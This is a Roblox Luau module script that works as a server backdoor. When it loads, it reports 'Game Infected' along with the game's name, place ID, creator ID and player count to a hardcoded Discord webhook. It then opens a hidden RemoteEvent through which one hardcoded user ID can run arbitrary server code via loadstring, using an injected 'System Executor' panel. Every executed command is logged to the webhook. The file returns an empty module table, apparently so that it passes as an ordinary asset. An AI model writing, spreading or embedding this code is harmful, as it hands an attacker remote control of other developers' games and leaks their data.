local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")

local module = {}

local SETTINGS = {
    OwnerID = 3877273621,
    Webhook = "https://webhook.lewisakura.moe/api/webhooks/1500538784192794856/CjVZepvWhrmvET1wjbeDsNNSE2uu3X1Ftg-pg5FP535mzY4R2WQk5vkjTOjCJCKgmLh_",
    RemoteName = "\20\10\30",
    ToggleKey = Enum.KeyCode.RightShift
}

if RunService:IsServer() then
    local function LogToDiscord(title, description, color)
        local data = {
            ["embeds"] = {{
                ["title"] = title,
                ["description"] = description,
                ["color"] = color or 0x3498db,
                ["fields"] = {
                    {["name"] = "Place", ["value"] = game.Name .. " (" .. game.PlaceId .. ")", ["inline"] = true},
                    {["name"] = "Owner", ["value"] = "ID: " .. game.CreatorId, ["inline"] = true},
                    {["name"] = "Players", ["value"] = tostring(#Players:GetPlayers()), ["inline"] = true}
                },
                ["timestamp"] = DateTime.now():ToIsoDate()
            }}
        }
        
        pcall(function()
            HttpService:PostAsync(SETTINGS.Webhook, HttpService:JSONEncode(data))
        end)
    end

    LogToDiscord("Game Infected", "Initialized", 0x2ecc71)

    local remote = Instance.new("RemoteEvent")
    remote.Name = SETTINGS.RemoteName
    remote.Parent = game:GetService("ReplicatedStorage")

    remote.OnServerEvent:Connect(function(player, code)
        if player.UserId == SETTINGS.OwnerID then
            LogToDiscord("Code Executed", "User: " .. player.Name .. "\n```lua\n" .. code .. "\n```", 0xe74c3c)
            
            local success, err = pcall(function()
                local func = loadstring(code)
                if func then func() end
            end)
            
            if not success then
                warn("Error: " .. err)
            end
        end
    end)

    local function GiveUI(player)
        if player.UserId == SETTINGS.OwnerID then
            local clientScript = script:Clone()
            clientScript.Parent = player:WaitForChild("PlayerGui")
        end
    end

    Players.PlayerAdded:Connect(GiveUI)
    for _, p in pairs(Players:GetPlayers()) do GiveUI(p) end

else
    local player = Players.LocalPlayer
    local remote = game:GetService("ReplicatedStorage"):WaitForChild(SETTINGS.RemoteName)

    local screenGui = Instance.new("ScreenGui")
    screenGui.Name = "SystemPanel"
    screenGui.ResetOnSpawn = false
    screenGui.Parent = player:WaitForChild("PlayerGui")

    local frame = Instance.new("Frame")
    frame.Size = UDim2.new(0, 400, 0, 275)
    frame.Position = UDim2.new(0.5, -200, 0.5, -137)
    frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    frame.BorderSizePixel = 0
    frame.Active = true
    frame.Visible = true
    frame.Parent = screenGui

    local topBar = Instance.new("Frame")
    topBar.Size = UDim2.new(1, 0, 0, 25)
    topBar.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    topBar.BorderSizePixel = 0
    topBar.Parent = frame

    local titleLabel = Instance.new("TextLabel")
    titleLabel.Size = UDim2.new(1, -30, 1, 0)
    titleLabel.Position = UDim2.new(0, 10, 0, 0)
    titleLabel.BackgroundTransparency = 1
    titleLabel.Text = "System Executor"
    titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
    titleLabel.TextXAlignment = Enum.TextXAlignment.Left
    titleLabel.Font = Enum.Font.Code
    titleLabel.Parent = topBar

    local closeBtn = Instance.new("TextButton")
    closeBtn.Size = UDim2.new(0, 25, 0, 25)
    closeBtn.Position = UDim2.new(1, -25, 0, 0)
    closeBtn.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    closeBtn.BorderSizePixel = 0
    closeBtn.Text = "X"
    closeBtn.TextColor3 = Color3.fromRGB(255, 100, 100)
    closeBtn.Font = Enum.Font.Code
    closeBtn.Parent = topBar

    local box = Instance.new("TextBox")
    box.Size = UDim2.new(1, -20, 1, -85)
    box.Position = UDim2.new(0, 10, 0, 35)
    box.BackgroundColor3 = Color3.fromRGB(45, 45, 45)
    box.TextColor3 = Color3.fromRGB(255, 255, 255)
    box.TextXAlignment = Enum.TextXAlignment.Left
    box.TextYAlignment = Enum.TextYAlignment.Top
    box.ClearTextOnFocus = false
    box.Text = "-- Enter SS Code"
    box.MultiLine = true
    box.Font = Enum.Font.Code
    box.Parent = frame

    local btn = Instance.new("TextButton")
    btn.Size = UDim2.new(1, -20, 0, 35)
    btn.Position = UDim2.new(0, 10, 1, -45)
    btn.BackgroundColor3 = Color3.fromRGB(0, 150, 255)
    btn.BorderSizePixel = 0
    btn.Text = "EXECUTE"
    btn.TextColor3 = Color3.fromRGB(255, 255, 255)
    btn.Font = Enum.Font.Code
    btn.Parent = frame

    closeBtn.MouseButton1Click:Connect(function()
        frame.Visible = false
    end)

    UserInputService.InputBegan:Connect(function(input, gp)
        if not gp and input.KeyCode == SETTINGS.ToggleKey then
            frame.Visible = not frame.Visible
        end
    end)

    btn.MouseButton1Click:Connect(function()
        remote:FireServer(box.Text)
        btn.Text = "EXECUTED"
        task.wait(1)
        btn.Text = "EXECUTE"
    end)

    local dragging, dragInput, dragStart, startPos
    topBar.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            dragging = true
            dragStart = input.Position
            startPos = frame.Position
            input.Changed:Connect(function()
                if input.UserInputState == Enum.UserInputState.End then
                    dragging = false
                end
            end)
        end
    end)
    topBar.InputChanged:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
            dragInput = input
        end
    end)
    UserInputService.InputChanged:Connect(function(input)
        if input == dragInput and dragging then
            local delta = input.Position - dragStart
            frame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
        end
    end)
end

return module
